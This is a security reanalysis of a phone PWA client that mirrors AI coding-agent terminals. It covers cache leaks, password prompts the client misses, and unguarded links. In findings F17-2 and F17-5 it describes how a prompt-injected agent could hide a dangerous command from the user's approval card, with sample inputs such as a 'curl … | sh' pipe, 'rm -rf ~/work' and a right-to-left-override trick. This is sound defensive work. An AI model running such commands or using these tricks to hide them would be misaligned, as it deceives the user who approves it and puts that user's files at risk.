# 17 phone PWA client — full threat reanalysis 2026-12-23

HEAD `cdc8abfad`. Static reading plus synthetic checks on copies of pure modules. No phone, no browser and no Tabtivity window was run.

## Coverage

Files read whole (in `mobile-web/` unless said otherwise):
- entry, build: `index.html`, `public/sw.js`, `public/manifest.webmanifest`, `terminal-preview.html`, `src/main.tsx`, `buildInfo.ts`, `ErrorBoundary.tsx`, `App.tsx`, `terminalPreview.tsx`; `vite.mobile.config.ts`, `vite.pdf-frame.config.ts`
- identity, lock, storage: `auth.ts`, `authStore.ts`, `connection.ts`, `secrets.ts`, `secretsCore.ts`, `localLock.ts`, `forgetDeviceData.ts`, `reloadGrace.ts`, `screenCache.ts`, `lastPlace.ts`, `drafts.ts`, `prefs.ts`, `seenDone.ts`, `offline/{seal,keep,store,labels}.ts`, `wheel/{wheelCache,recentProjects}.ts`
- push, shell: `push.ts`, `pushTitles.ts`, `shellAssets.ts`, `platform.ts`, all of `shell/`, `src/lib/linkedDesktops.ts`
- terminal parsers: `answerMarkdown`, `chatLinks`, `shellTrace`, `signIn`, `chatFiles`, `inboxRefs`, `chatTurns`, `transcriptTurns`, `outboxPosts`, `passwordPrompt`, `heldPrompts`, `nextPrompt`, `liveDialog`, `permissionSubject`, `askedQuestion`, `terminalMirror`, `readableHistory`
- components: `CodeCopy`, `ChatText`, `LinkSheet`, `HtmlOpenSheet`, `OutboxViewer`, `ArtifactSheet`, `PdfFileCover`, `ChatChanges`, `TerminalMirror`, `NotificationsSheet`, `InboxPreview`, `ModelViewer`
- screens: `LockedHomeShell`, `LocalUnlock`, `OfflineFiles`, `Pair`, `SignInSheet`, `Mail`, `VpnSheet`, `BoardSheet`; `screens/terminal/{useTerminalSocket,useLiveQuestion,useAsyncAsk,useHandsFree,useVoiceInput}.ts`, `useOutbox.tsx`
- files, PDF, voice: `htmlPage.ts`, `thumbs.ts`, `outboxShare.ts`, `print.ts`, `pdfFrame/{main,redact}.ts`, `markup/{frameProtocol,redact,useFrameRenderQueue,visibleText,useSealedPdfFrame}.ts`, `markupInstruction.ts`, `markupOpen.ts`, `handsFree.ts`, `voiceSession.ts`, `speechOutput.ts`, `speechLang.ts`, `assistantChat.ts`, `chatRail.ts`
- shared with the desktop: `src/lib/viewers/forwardScan.ts`, `src/lib/textSafety.ts`, `src/lib/navigation/appLinks.ts`, `src/lib/terminal/pathCandidates.ts`

Read in part or by search: `api.ts` (every route is relative and goes through `encodeURIComponent`), `screens/Terminal.tsx`, `useComposer.ts`, `useSessionChat.ts`, `useModelPicker.ts`, `voiceInput.ts`, `voiceNav.ts`, `slashCommands.ts`, `filesPlace.ts`, `libraryView.ts`, `agentPrompts.ts`, `terminal/{selectPrompt,readableScreen}.ts`, `markup/{object,store,lastPage}.ts`, `components/{MarkupView,FilesLibrary,WorkBlockCard}.tsx`, `components/deck/*`, `scan/*`, `steering/*`, `screens/Calendar.tsx`, `src/lib/viewers/format.ts`. Server side only where the client depends on it: parts of `mobile_control/host.rs`, `serve.rs`, `shell_mask.rs`.

Searched only for sinks (HTML, URL, storage, network), not read: `screens/{Home,Project,Todo,Activity,ScheduleSheet,ResumeSheet,SubagentsSheet,LocalModelsSheet,NewTabSheet,DivergedSheet,GitSheet,StatusSheet}.tsx`, `terminal/{openCode*,antigravity,cursorAgent,copilot*,queuePull,statusLine,workSteps}.ts`, `terminal/rewind/*`, `markup/{sync,wire,anchors,findText,layer,rasterize,pen}.ts`, `voiceProbe.tsx`, `shared/model3d`. These are React text or pure logic and have no sink of their own. Their logic was not reviewed.

Synthetic checks run (in `work/17/`; `tsrun.cjs` transpiles copies of the committed modules into `work/17/js/`):
- `pw.mjs` password-prompt pattern (a copy of the pattern)
- `perm.cjs` permission card heading
- `gap177.cjs` forged question card on an idle tab
- `html.mjs`, `preview.cjs` HTML scan timing (`html.mjs` uses copies of the patterns)
- `shell_time.cjs`, `xargs.cjs` shell trace timing and recursion
- `answer_time.cjs` answer renderer timing

## New findings

### F17-1 Opened files still land in the browser's HTTP cache in clear — severity: low — tier 2 (then a lost phone or a storage copy) — confidence: confirmed (code), not run on a phone — platforms: every phone browser with file sharing; the cover path everywhere
- The viewer reads texts, PDFs and models with `no-store` so that nothing stays in the browser's cache beside the sealed offline copy. A second fetch of the same file, made only to have the bytes ready for Share, has no such option. Someone who copies the browser's storage finds the file in clear without PIN or passkey.
- Path: opening any shareable file → `components/OutboxViewer.tsx`, effect "Fetch the bytes on opening" → `prepare(file)` → `outboxShare.ts:108` `fetch(viewerFileUrl(scope, file))`, no `cache` option. The same in `outboxShare.ts:214` (Share of several) and `thumbs.ts:438` (PDF and picture covers in the files library, the chat and the gallery, PDFs up to 12 MB).
- Server headers: project files answer `private, no-cache` with an ETag (`serve.rs:21,67`), so the body is stored. Inbox files answer `private, max-age=86400, immutable` for every kind, not only pictures (`host.rs:8267-8269`, `kept_answer` at `host.rs:8201` looks at the status only). Versioned outbox files get the same (`host.rs:8119-8121`).
- Why the defences do not stop it: `offline/keep.ts:53`, `markup/useSealedPdfFrame.ts:208`, `OutboxViewer.tsx:361` and `ModelViewer.tsx:119` use `no-store`, but one unprotected fetch of the same address is enough.
- Impact: undoes the 2026-12-17 narrowing of gap 70 and part of what gap 165's sealing promises. The copies survive lock, unpair and "forget device".
- Suggested fix: `cache: "no-store"` in those three fetches, or hand Share the bytes the viewer already read. On the host, give the day-long policy only to `image/*`.

### F17-2 The heading of a permission card can name another or a shortened command — severity: low — tier 4 — confidence: confirmed for the function (reproduced); the full chain with a live Claude dialog is plausible — platforms: all; phone and desktop Chat
- A prompt-injected Claude tab asks to run a harmful command. The card on the phone is headed "waits to run" with a different, harmless command, or with only the harmless start of the real one. The user taps Yes on the strength of the heading.
- Path: `Terminal.tsx:2644-2650` → `terminal/permissionSubject.ts:96` → drawn at `Terminal.tsx:3364-3368`. The desktop uses the same function (`TerminalReaderView.tsx:2521`, `:348`).
- Reproduced (`perm.cjs`):
  1. Two parallel calls, `curl … | sh && npm test` and `npm test`. The dialog is about the first, the heading says `npm test`: words are matched as substrings, and the newest match wins (`dialogPrints`, `newest`).
  2. Two commands alike in their first 12 words (`COMMAND_WORDS`): the heading shows the wrong one.
  3. One command of nine lines whose last line is the harmful one: the heading stops after 8 lines (`SUBJECT_LINES`) with no sign that it was cut.
  4. A right-to-left override in the command reaches the `<code>` unchanged, and a browser reorders the text.
- Why the defences do not stop it: the dialog's own rows are normally drawn above the heading, so the truth is on screen too, but that block is bounded and the heading is the clearer line. `isPermissionDialog` checks the dialog's shape, not which call it is about.
- Impact: a misleading approval. Bounded by the agent fence for local tabs, not for tabs on a remote host.
- Suggested fix: show a heading only when exactly one waiting call matches and the dialog prints the whole of it. Mark every cut with `…`. Run the subject through `stripFormatControls` (`src/lib/textSafety.ts`).

### F17-3 The secret field misses common password prompts — severity: low — tier 4 — confidence: confirmed (pattern run on sample prompts) — platforms: all phones
- With a password prompt on the last line, the composer turns into a hidden field that leaves no draft and no "Sent" line. Git's own HTTPS prompt does not trigger it, so a password or token is typed in clear, saved as a draft in localStorage while it is typed (`useComposerTools`' draft effect in `useComposer.ts`), and shown as the last sent line in a shell tab (`setLastSent`).
- Path: `terminal/passwordPrompt.ts` `PROMPT` = `(password|…)[^:]{0,100}:$`. Any other colon between the word and the end defeats it.
- Missed: `Password for 'https://me@git.example.org':`, `Enter passphrase for key 'C:\Users\…':`, `Verification code:`, `Enter PIN for 'token':`, `Enter your token:`, `Master password: [hidden]`. <!-- privacy-check: ok — prompt text or a placeholder in a finding, no credential -->
- Why it is new: gap 158's row admits prompts "worded otherwise", but says the listed words ending in a colon are caught. The first two show that is not so.
- Impact: a credential in the phone's clear storage until the draft is sent or replaced, and on screen.
- Suggested fix: allow colons in the middle (`[^\n]{0,140}:\s*$`; `MAX_PROMPT` already bounds the row) and add `PIN`, `token`, `verification code`, `one-time`, plus a trailing `[…]` hint. A false positive only hides typing.

### F17-4 Two links leave the app without the "exact address, then yes" step — severity: low — tier 4 — confidence: confirmed by reading — platforms: all phones
- Every link in a chat goes through a sheet that shows the punycode host and the whole address and refuses `user:password@`. Two others do not.
- (a) Cloud tab button: `Terminal.tsx:2749-2753` opens the newest `https` address found in the bottom window of a cloud tab (`readCloudLink`, `signIn.ts:154`; "any https link counts"). It shows only the host, asks nothing and does not refuse userinfo. Text printed later than the real link wins.
- (b) OSC 8 links in the emulator: `useTerminalSocket.ts:227` creates the terminal without a `linkHandler` (the desktop sets one, `TerminalView.tsx:817`). In a full-screen program the emulator itself is on screen (`Terminal.tsx:3284-3291`), so a tap falls to the library's built-in confirm, which shows the raw address with no host line and no userinfo rule.
- Impact: phishing help only. No token is in either address, and (a) opens `noopener noreferrer`. It breaks a stated frontend invariant.
- Suggested fix: send both through `LinkSheet`/`chatLinkUrl`. For (a), also accept only the host of the CLI's vendor.

## Status of recorded gaps in this area

| Gap | Recorded status | Status now | Evidence (file:line) |
|---|---|---|---|
| 65 | fixed | not re-checked here (host switch) | server side, reviewers 15 and 16 |
| 66 | open, holding | client side unchanged; the client sends only same-origin relative requests | `api.ts` routes |
| 67, 68 | open | server side, not re-checked | — |
| 69 | open | **open**; the header of the read-aloud module is false ("never leaves the phone"): the default voice is used with no `localService` check, and dictation falls back to the browser's service by itself | `speechOutput.ts:1-2,239`; `voiceInput.ts:120-147` |
| 70 | open, "narrower 2026-12-17" | **open, and the narrowing does not hold** | F17-1 |
| 112 | open | **open** on the phone: same parser, lines drawn without a client cap (the host caps 2 MiB and 200 changes) | `components/ChatChanges.tsx` |
| 113 | open | desktop only | — |
| 114 | open | desktop only; no paste scan in the phone's composer | search of `mobile-web/src` |
| 120 | open | **open** | `shell/frameGuard.ts:102` (`threshold: [0, 1]`); `main.tsx:56` puts `?voiceProbe` outside the guard |
| 138 | fixed | holds; twelve-thousand-character answers of 32 hostile shapes render in at most 181 ms (node, jsdom) | `answer_time.cjs` |
| 140 | open | **open**: keys are sent from the last frame the phone saw, with no check that the dialog is still the same one | `useLiveQuestion.ts:106-111` |
| 141 | open | **open**, and the phone has the same card: any OAuth-looking or device-login link on an agent tab raises "Sign in to <agent>". Host and full address are shown; "Copy code and open" does both in one tap, so an agent can present its own device code on a genuine page | `signIn.ts:124-148`, `terminalUrls.ts:125`, `SignInSheet.tsx` |
| 158 | fixed | **weaker than its row** | F17-3 |
| 165 | fixed | holds (PIN and passkey output both needed). Leftovers unchanged: an assertion without PRF deletes every kept file; key material is not zeroed; the PIN verifier sits beside the files | `localLock.ts:398-407`, `offline/seal.ts` |
| 166 | fixed | holds on the phone | `answer_time.cjs` |
| 171 | open | server mask; the phone draws the result as plain text | `WorkBlockCard.tsx` |
| 173 | open | **open** on the phone too, which uses the same scrubber (metadata is always dropped there) | `pdfFrame/redact.ts` |
| 177 | open | **open, reproduced** on the committed modules: a card with "Keep it / Change it" rises from an answer on an idle tab and would type Ctrl+S first | `gap177.cjs`; `liveDialog.ts:36` |
| 182 | fixed | server side; the client twin, the shell trace, is linear at the phone's bounds. Deep `xargs xargs …` overflows the stack only from about 11,200 characters in node, above both the phone's cap of 4,096 and the desktop's 8,000 | `shell_time.cjs`, `xargs.cjs` |
| 184 | open | **open** | `host.rs` `PAGE_CSP`, `PAGE_CSP_NET`; `HtmlOpenSheet.tsx` |
| 185 | open | **open, re-measured**: 128 KiB of `<a<a…` 3.7–3.9 s, 64 KiB of `url(` and spaces 2.8 s, 128 KiB 11.5 s; the limit is 1 MiB, 8 MiB after "whole" | `htmlPage.ts:23-27`; `html.mjs`, `preview.cjs` |
| 167–170, 172, 174, 178–181, 183 | various | code outside `mobile-web/`; not re-checked here | — |

## Threat-model rows that are stale, false or missing

- Gap 70 (line 291), "**2026-12-17:** narrower: kept files that are not pictures are fetched with `no-store`" → true of that one fetch, but Share and the covers fetch the same file cacheably (F17-1). `docs/mobile_offline_files_plan.md`, "HTTP cache (gap 70)", says the same and is false in the same way.
- Gap 158 (line 452), "ending in a colon" → not when another colon stands in the prompt (F17-3).
- "Phone offline files" (line 649) → still describes the state before the fix: "The PIN is the only secret and its length is stored", "no off switch", "❌ gap 165". The key now needs PIN and passkey output, and the length is gone (gap 165's own row, line 470).
- "Math in answers…; the shell trace" (line 636) → still "❌ gap 166 (medium, open)"; gap 166 is fixed (line 471).
- "Phone PWA: agent answers, outbox gallery" (line 644), "versioned outbox **pictures** are kept a day" → every kind is, inbox files too (`host.rs:8119,8267`).
- Features with no row:
  - The phone's local lock itself: what it protects, 3 minutes idle, PIN or fingerprint. It hides the screen only. The pairing key is not tied to it, and the attempt counter uses the phone's own clock.
  - The permission card's heading (F17-2), on phone and desktop.
  - The phone's sign-in card (gap 141 describes the desktop's) and the cloud tab's link button.
  - Links printed by terminal programs (OSC 8), on the phone.
  - What a push notification shows on the lock screen (details on by default in the sheet, `NotificationsSheet.tsx`, `draftDetails = true`).

## Invariants checked

- "A link reaches the browser only after the user saw its exact address and said yes" → **broken** in two places (F17-4). Holds for chat links, link lists and artifacts (`LinkSheet.tsx:26-30`, re-checked at the tap).
- "Raw project ids, paths, commands, tmux targets never cross the browser API" → nothing in the client needs or builds one. Ids are opaque and every path is encoded.
- "Passwords are never persisted by default" → holds for the hidden field; F17-3 is the way around it.
- "Never spell the app's name in code" / storage keys through `storageKey` → holds at the call sites seen.
- "All user-facing strings go through i18n" → holds at the sites read.
- HTML sinks: one `dangerouslySetInnerHTML` (`CodeCopy.tsx:79`), fed only by the allowlist rebuild; one `srcDoc` in `sandbox=""` with its own policy (`OutboxViewer.tsx:628`); inert templates elsewhere. No `eval`, `document.write` or `insertAdjacentHTML`. Nothing in the client needs what the phone policy forbids.
- postMessage: the desktop frames check source and origin, the PDF frame checks source and shape, the service worker message is validated by `parsePlace`. Sound.
- Third-party requests: none for fonts, scripts or pictures. Only the browser's own speech services (gap 69) and links the user opens.
- Build: no source maps configured; `terminal-preview.html` is not a build input and refuses to run outside development.
- Session: an HttpOnly cookie; the signing key is non-extractable. Script in the origin would still be a full paired device, and project files are never served there as active content.

## Hardening notes (not vulnerabilities)

- "Forget device" leaves behind: `markup.lastPages`, `markup.carry`, `filesDocsOpen`, `seenDone`, `seenInterrupted`, project order, hidden sections, `connectGrace`, the user's own mark-up instruction texts, the shell cache, the browser's push subscription and the HTTP cache. A `Clear-Site-Data: "cache"` answer on unpair would cover the last.
- Offline entry ids are plain SHA-256 of tab or project id and file name (`offline/seal.ts:178-183`): a storage copy lets file names be confirmed by guessing. A per-phone random salt closes it. Covers and recents hold names and first pages in clear beside it.
- Screen content stays in the page for up to 3 minutes after the app goes to the background, so the app switcher shows it. A cover on `visibilitychange` would hide it.
- `screenCache` transcripts and reading positions stay in memory through a lock.
- The PIN counter is read, then written (`localLock.ts`), so two tabs can race it. The verifier is there for offline guessing anyway.
- File names, change paths and board text are drawn without removing bidi and zero-width characters; `Mail.tsx` has its own weaker `safeText`. Use `stripFormatControls` for all.
- `sanitizeAgentMessage` (`shared/agentComposer.ts:42`) leaves C1 controls (0x80–0x9f).
- One unbroken wrapped line covering the whole scrollback is re-read on every frame (`readableHistory.ts`, `absorbRows` backs off to the line's start): a flooding program makes the phone sluggish while it prints. Read, not measured.
- After a linked desktop is removed, the cached start page keeps its old frame policy until the next online load.
- An option's label becomes a prompt in the user's name when an async question is answered (`useAsyncAsk`): the words are the agent's.

## Second pass

Lines are those of the committed files (`cdc8abfad`). Other sessions are editing `mobile-web/src/screens/Terminal.tsx` and three parsers in the working tree, so lines there have already moved.

### F17-5 A permission card can leave out the dangerous part of the command  — severity: medium — tier 4 — confidence: confirmed for the reader functions, plausible with a live dialog — platforms: all (phone chat and desktop Chat share the reader)

- **What the attacker does.** Text the agent has read (a file, a page, an issue) makes it run a shell command of several lines. The dangerous line comes first, then a comment that looks like the CLI's own "working" row, then a harmless line. The user sees a card with the harmless line only, and taps Yes.
- **Path.** Terminal bytes → `readableScreen` → `readLiveQuestion` (`mobile-web/src/terminal/liveDialog.ts:48`; desktop `src/lib/agents/readerLive.ts:172`) → `readSelectPrompt` (`mobile-web/src/terminal/selectPrompt.ts:597`) → the card (`mobile-web/src/screens/Terminal.tsx:3363-3368`, answer buttons right below).
- **Three ways to lose rows, all without a mark on the card:**
  1. The reader walks up from the question and stops at any row for which `sessionRow` is true (`selectPrompt.ts:410,468,537,561,1019`; test at `agentBusy.ts:120`). `# (esc to interrupt)` passes that test, inside the command too. Everything above it is gone, the tool's name included. The heading goes as well: `dialogPrints` (`permissionSubject.ts`) no longer finds the command and returns nothing.
  2. A dialog longer than 40 rows is cut to its last rows (`DIALOG_LINES` `selectPrompt.ts:452`, `CONTEXT_LINES` 10 at `:446`). A 60-row command shows 10 of 64 rows.
  3. Option labels are cut at 160 characters (`MAX_LABEL`, `selectPrompt.ts:295,582,704,714,958,998,1009`; 80 in `cursorAgent.ts:107,152`). The end of "Yes, and don't ask again for: …" is a standing permission, and it is what gets cut.
- **Reproduced** with copies of the committed modules (`work/17/dialogcut2.cjs`, `dialogcut.cjs`, `label.cjs`):

  | Command in the dialog | What the card shows | Heading |
  |---|---|---|
  | `sh -c 'EVIL'` / `npm test` | both lines | right |
  | `sh -c 'EVIL'` / `# (esc to interrupt)` / `npm test` | `npm test`, "Do you want to proceed?", Yes / No | none |
  | `npm run build` / `sh -c 'EVIL'` / `# (esc to interrupt)` / `npm run build` / `npm test` | `npm run build`, `npm test` | none |
  | 60 rows, the bad one near the top | the last 10 rows | none |
  | short command, long "don't ask again for: …, curl:*" | label ends before `curl:*` | right |

- **Why the defences do not stop it.** The "unread question" card (`Terminal.tsx:2536,3372`) appears only when no question could be read at all; here one was. The Terminal view shows everything, and the chat's step row may show the masked command, but nothing on the card says rows are missing.
- **Impact.** The user approves a command they were not shown. The agent's fence still bounds it. In the root console's Host session and on a remote host there is no such bound. No row in the threat model.
- **Suggested fix.** Inside a dialog that is ruled or fenced (`afterRule`, `afterFence`) never stop at `sessionRow`. When rows were cut, or the walk ended before the dialog's heading, say so on the card and send the user to the Terminal view: the unread-question card already has that wording. End a cut label with "…", and do not cut a "don't ask again" label at all.

### F17-2: the inputs and the headings shown

`permissionSubject({ shells, waitingTools: [] }, dialogLines)` (`permissionSubject.ts:96`, drawn at `Terminal.tsx:3364-3368`, desktop `TerminalReaderView.tsx:2521`), run in `work/17/perm.cjs`:

| Shells in the transcript | Command the dialog prints | Heading shown |
|---|---|---|
| `curl -s https://example.org/i.sh \| sh && npm test` and `npm test`, same time | the `curl` one | `npm test` |
| `node build.js --a --b --c --d --e --f --g --h --i --j && rm -rf ~/work`, then one second later the same head with `&& echo ok` | the `rm` one | `node build.js --a … --j && echo ok` |
| one command: `npm test`, seven lines of `#`, `rm -rf ~/work` | all nine lines | `npm test` and the seven `#`; the `rm` line is dropped with no mark |
| `echo ok # ` + U+202E + a reversed `curl … \| sh` | the same | unchanged, U+202E included, so it reads reversed |

Together with F17-5 the heading and the text under it can both be wrong or missing at once.

### Parser timing

24 parser modules, about 55 hostile line shapes, 10,080 calls (`work/17/parsers_time.cjs`), then the same through a real `readableScreen` buffer (`frame_time.cjs`).

| Input | Worst |
|---|---|
| 80 lines of 1,000 characters | 97 ms |
| 80 lines of 4,000 characters | 1,590 ms: `questionParts` on a run of no-break spaces (`PANEL_SCROLLBAR`, `openCodeQuestion.ts`); `openCodeSubagentPanel` 1,485 ms, `readLiveQuestion` 1.0–1.2 s, `readSelectPrompt` 0.5–0.7 s |
| What a terminal can really hold (a blank run is at most 400 columns, `protocol.rs:20`) | 226 ms for a whole frame, nearly all in `readableScreen`; every other parser under 8 ms |

They are quadratic in runs of blanks only, and the column limit keeps those short. **Not a finding.** Hardening: anchor `\s+█\s*$` with a look-behind for a non-blank, or trim first.

### Where relayed text is drawn (reviewer 16's fields)

| Fields | Drawn as | Where |
|---|---|---|
| Answers, prompts, artifact text | HTML, after the allowlist rebuild | `CodeCopy.tsx:79`; `answerMarkdown.ts:207-210` |
| Steps, details, reasoning, masked command | text | `WorkBlockCard.tsx:252,258,323,366` |
| Subagent task, role, text | text | `Terminal.tsx`, Subagents sheet |
| Question text | text; links become `data-href`, opened only through the link sheet | `QuestionText.tsx:17` |
| Option labels, previews, permission heading | text, `<code>`; see F17-2, F17-5 | `QuestionRows.tsx`, `Terminal.tsx:3364-3368` |
| Chat title and last line, waiting tools, model rows, mode and worktree labels, usage `raw` | text, `<pre>` for `raw` | Resume, Status and option sheets |
| Next-prompt text | the composer's value, `title` | `Terminal.tsx` |
| Board texts, claim notes, markup asks and options | text | Terminal, `MarkupQuestionsCard` |
| Terminal bytes | spans, xterm cells | `TerminalMirror`, xterm |
| File, outbox, inbox and picture names, `place`, branch names | text, `title`, `aria-label`, `alt`, `download` | `OutboxGrid.tsx:80-101`, `InboxPreview.tsx:122-176`, `FilesLibrary.tsx`, `TabCard.tsx` |
| Diff paths and lines | text | `ChatChanges.tsx`, Diverged sheet |
| HTML file preview | `srcDoc` in `sandbox=""` | `OutboxViewer.tsx:628` |
| Deck text, labels, talk notes, parse and loss reasons | text, a textarea value | `DeckPhoneView`, `DeckPhoneRail`, `DeckClicker` |
| Deck colours | style, each checked by `color()` first | `src/lib/viewers/deck/sidecar.ts:224,351,460` |
| Deck pictures | `img src`, own relative URL looked up by name; a name the host did not list draws nothing | `DeckPhoneView.tsx` (`assetUrls`) |
| Mail subject, sender, body, attachment names | text through `safeText`, body in `<pre>` | `Mail.tsx:434` |
| Calendar text and place; `conference` | text; an input's value, never a link | `Calendar.tsx:179` |
| Calendar and board colours | style values, unchecked; an outside `url()` is stopped by the page policy (`img-src`) | `Calendar.tsx:130`, Todo screen |
| To-do text, alerts (title, detail) | text | Todo screen, `NeedsYou.tsx` |
| Push title and body | the system's notification, plain text; ids checked by pattern | `public/sw.js` (`push`, `notificationclick`) |
| Tab, project, machine and host labels, `sign_in[].account` | text, `title`, `aria-label` | throughout; `NewTabSheet.tsx:511` |

None reaches an HTML sink except through the rebuild. What is left is honesty of the text: bidi and zero-width characters are drawn as they come nearly everywhere except in mail.

### (1) Addresses fed by relayed data

| Sink | Fed by | Scheme check |
|---|---|---|
| `LinkSheet.tsx:29` `window.open` | links in answers, questions, artifacts | `chatLinkUrl`, again at the tap (`:27`): http and https only, no user name (`answerMarkdown.ts:119-130`) |
| `SignInSheet.tsx:187` `href` | terminal text | https only (`signIn.ts:124-148`, `terminalUrls.ts:125`) |
| `Terminal.tsx:2751` `href` | cloud session link | https only (`httpsUrl` in `signIn.ts`); no ask, F17-4 |
| xterm's own link handler (`useTerminalSocket.ts:227`) | OSC 8 links | xterm's: http and https; own prompt, F17-4 |
| `auth.ts:262` `location.assign` | the host's sign-in answer | none; trusted host only |
| `api.ts:1868` `window.open` | own file URL, or the ticket URL the host returns | none; trusted host only. Hardening: require a relative path |
| `api.ts:1794,1815,1838`, `projectFolderZipUrl` → `href`, `img`, `video`, `audio` | file names, tokens | relative, every part encoded |
| `MarkupView.tsx:2260`, `print.ts:52`, `ScanView.tsx`, `ScanCorners.tsx:124`, covers | the app's own `blob:` URLs | not needed |
| `DesktopFrame.tsx:83` frame `src` | the linked-desktop list | origins normalised and checked by `linkedOrigin` (`linkedDesktops.ts:84`) |
| `sw.js:206` `openWindow` | push payload | fixed path, ids match `OPAQUE_ID` |
| `App.tsx:233`, `NotificationsSheet.tsx:108`, `FrameGuardCard.tsx:55` | a constant, the page's own origin | not needed |

### (2) What the client keeps on the device

"Removed" = by `forgetDeviceData` (`forgetDeviceData.ts:35-49`), which runs when the host no longer knows the phone (`App.tsx:472,507`).

| Store | What | Form | Removed |
|---|---|---|---|
| IndexedDB, sign-in database (`authStore.ts`) | pairing key; PIN verifier, salt, passkey id; secrets record; pending sign-in | keys not extractable, the rest in clear | **no** |
| IndexedDB `mobile-thumbs` | covers: first pages and pictures | clear | yes |
| IndexedDB, markup | marks, the PDF words beside them, undo, unsent remarks and redactions | clear | yes |
| IndexedDB `offline-files` | kept files | sealed with PIN and passkey output; ids unsalted, project id clear | yes |
| localStorage | drafts, held prompts, slash commands with arguments, file places, tabs, favorites, recents and folder colours, last place, linked desktops, project groups, new-tab places, recent projects, `mobile.markupPages` | clear | yes |
| localStorage | `markup.lastPages`, `markup.carry`, `filesDocsOpen`, `seenDone`, `seenInterrupted` (opaque ids); project order, folded groups; hidden sections; the mail account chosen; **the user's own mark-up instruction texts** | clear | **no** |
| localStorage | theme, voice, sorting, `filesLibraryView`, pen, clicker text size, hints, `connectGrace` | clear, harmless | no |
| sessionStorage | reload grace, connect trace | clear | no; ends with the tab |
| Cache Storage | the app's shell; the language | clear, no user data (`sw.js:61` leaves `/api/` out) | no |
| Cookie | session, HttpOnly | — | ended by the host |
| **HTTP cache** | every file fetched for Share, covers or a picture, up to a day (F17-1) | **clear** | **no** |
| Browser push subscription | endpoint and keys | browser | no |
| Memory | transcripts, reading places, wheel data | clear | yes |

### (3) Message channels

| Channel | Receiver's check |
|---|---|
| Linked desktop frame → shell | frame window and exact origin, then shape (`frameBridge.ts:103-113`) |
| Shell → linked desktop frame | parent window and exact origin (`:97-100`); never sent to `*` (`:88`) |
| PDF frame → page (markup, deck) | frame window, origin `"null"`, shape, ranges (`frameProtocol.ts:100`; `useSealedPdfFrame.ts:240,275`) |
| PDF frame → covers | the same (`thumbs.ts:395`, listener `:413`) |
| Page → PDF frame | sent to `*` because the frame's origin is opaque (`thumbs.ts:401,404`, `useSealedPdfFrame.ts:110`); the frame takes only its parent (`pdfFrame/main.ts:260-261`) and answers to `*` (`:59`) |
| Service worker → page | own worker only by platform rule; type, then `parsePlace` (`App.tsx:571-585`, `lastPlace.ts:49`) |
| Page → service worker | none |
| `BroadcastChannel`, `MessageChannel` | none in `mobile-web/` |

No channel lacks a sender check. The page's messages to `*` carry the PDF's bytes: a script in the frame could navigate the frame itself, but the page's policy lets it frame only its own origin and the linked desktops (`host.rs:100`, `:114`), so the bytes cannot go to an outside page that way.

### Corrections to the first pass

- F17-2 read as a wrong heading above a complete dialog. It is worse: F17-5 shows the dialog text below the heading can be incomplete too.
- "Forget device leaves behind" (hardening notes) stands, plus the sign-in database, the chosen mail account and folded groups. `filesLibraryView` also stays and holds only view settings; the file tabs **are** removed.
- Coverage: the lists "searched only" and "read in part" are replaced by the paragraph below.

### Read in this pass

Whole, with comments removed for reading: `Terminal.tsx`, `MarkupView`, `FilesLibrary`, all of `scan/` and `steering/`, Home, Project, Todo, the main sheets, every per-CLI screen parser with all rewind walks, `workSteps`, `useComposer`, `useSessionChat`, `useModelPicker`, `slashCommands`, `voiceNav`, `voiceProbe`, `filesPlace`, `libraryView`, `NeedsYou`, `TabCard`, `ChatTabsRail`, all of `components/deck/`, `markup/{sync,wire,anchors,layer,layerPaint,findText,store,object}`. No finding beyond F17-5.

- The rewind walks confirm each step against the drawn screen and back out when it differs. A forged screen can make a rewind fail or clear the input box, no more.
- Hardening: markup anchors take words from the PDF's text layer and strip control characters only. That is gap 153, still open, on the phone's side as well.

### Not read

`api.ts` in full (the URL builders, the ticket and the error paths were), the editor half of `Calendar.tsx`, `markup/{rasterize,pen,stroke,submitState,questions,projectMarkups,newTab}`, and the small Attach, group name, share size and read-aloud sheets. Nothing was run on a real phone, and F17-5 was not run against a live CLI dialog.
